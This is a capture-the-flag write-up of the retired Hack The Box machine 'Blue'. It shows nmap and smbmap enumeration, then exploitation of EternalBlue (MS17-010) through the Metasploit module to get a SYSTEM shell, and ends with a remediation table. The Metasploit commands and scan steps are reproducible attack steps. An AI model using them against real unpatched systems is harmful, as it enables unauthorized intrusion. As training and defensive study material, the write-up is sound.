# Hack The Box — Blue

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows 7 Professional SP1 (Build 7601)
**Target IP:** 10.10.10.40
**Skills:** SMBv1 remote code execution via EternalBlue (MS17-010 / CVE-2017-0143 / CVE-2017-0144)
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Blue is a deliberately unpatched Windows 7 host whose entire attack surface is SMB. Nmap's version detection and vulnerability scripts both point directly at **MS17-010 (EternalBlue)** — an SMBv1 kernel-level remote code execution bug that requires no credentials — and running the matching Metasploit module against the box gives a SYSTEM shell in a single step, with no separate privilege-escalation phase needed.

## Enumeration

### Nmap
A full port scan shows the classic Windows-host fingerprint: `msrpc`, `netbios-ssn`, and `microsoft-ds` (SMB) all exposed, which is enough on its own to identify the host as Windows without yet knowing the version. Nmap's SMB scripts narrow this down further and flag something operationally important before any exploit is even considered: **SMB message signing is disabled**. Signing exists to let a client cryptographically verify that SMB packets haven't been tampered with in transit; with it off, the server will also accept unsigned/relayed traffic, which matters for SMB relay-style attacks in general, even though this particular box doesn't require that technique.

Nmap's `smb-os-discovery` identifies the host precisely as **Windows 7 Professional SP1 (Build 7601)** — a version whose supported lifecycle had SMBv1 enabled by default, and critically, one that falls inside the window of builds affected by MS17-010 if unpatched.

### SMB enumeration
```bash
smbmap -H 10.10.10.40 -u "blah" -p "dgdg"
```
Shares are visible but contain nothing immediately useful — the point of this step isn't to find loot on the shares, it's to confirm SMB is reachable and to get a read on what guest/null-session access looks like before moving to vulnerability scanning.

```bash
nmap -p 445 --script vuln -oA scans/nmap-smbvulns 10.10.10.40
```
This returns a direct, explicit finding:
```
smb-vuln-ms17-010:
  VULNERABLE:
  Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
  IDs: CVE:CVE-2017-0143
```

## Initial Access / Privilege Escalation

**Technique: MS17-010 "EternalBlue" — SMBv1 kernel-level RCE (CVE-2017-0143/CVE-2017-0144)**

This box collapses initial access and privilege escalation into a single exploit, because the vulnerability itself executes code in kernel context — there's no intermediate low-privilege foothold to escalate from.

The underlying bug lives in how the **SMBv1 server** in affected Windows builds handles certain crafted Transaction requests. By sending specially-structured SMB packets (an empty/oversized Transaction setup combined with manipulated Fast I/O dispatch pointers), an attacker can trigger a buffer overflow in kernel pool memory that `srv.sys`/`srv2.sys` allocates to service the request. Because this memory corruption happens inside the kernel — not inside a user-mode service — the resulting arbitrary code execution runs with the highest possible privilege level, `NT AUTHORITY\SYSTEM`, from the very first packet that lands. This is exactly why EternalBlue is categorized as critical and unauthenticated: no valid SMB credentials are required to trigger it, only that SMBv1 be reachable and unpatched, which is confirmed above.

The exploit was originally developed by the NSA's Equation Group and was leaked and published by the Shadow Brokers in April 2017; Microsoft had already shipped a fix a month earlier as **MS17-010**, meaning a box still vulnerable to it (like this one) represents a host that was deliberately left without that specific security update. The same exploit was weaponized months later as the propagation mechanism for the WannaCry ransomware outbreak, which is part of why this specific CVE pair is one of the most referenced in offensive security training.

Exploiting it via Metasploit:
```
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 10.10.10.40
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST <attacker IP>
msf6 exploit(windows/smb/ms17_010_eternalblue) > run
```
The module first validates the target against the same conditions Nmap's NSE script checked for, then sends the crafted SMB packets to trigger the kernel overflow and land a Meterpreter/shell session running as SYSTEM.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| EternalBlue / MS17-010 (SMBv1 RCE) | Kernel-level buffer overflow in SMBv1's Transaction request handling (`srv.sys`) | Apply MS17-010; disable SMBv1 entirely on any host that doesn't explicitly require it for legacy compatibility |
| SMB signing disabled | Server accepts unsigned SMB traffic | Enforce SMB signing (and, where feasible, SMB encryption) via Group Policy to prevent tampering/relay of SMB sessions |

## Tools Used
- Nmap (service detection + `smb-vuln-ms17-010` NSE script)
- smbmap
- Metasploit Framework (`auxiliary/scanner/smb/smb_ms17_010`, `exploit/windows/smb/ms17_010_eternalblue`)
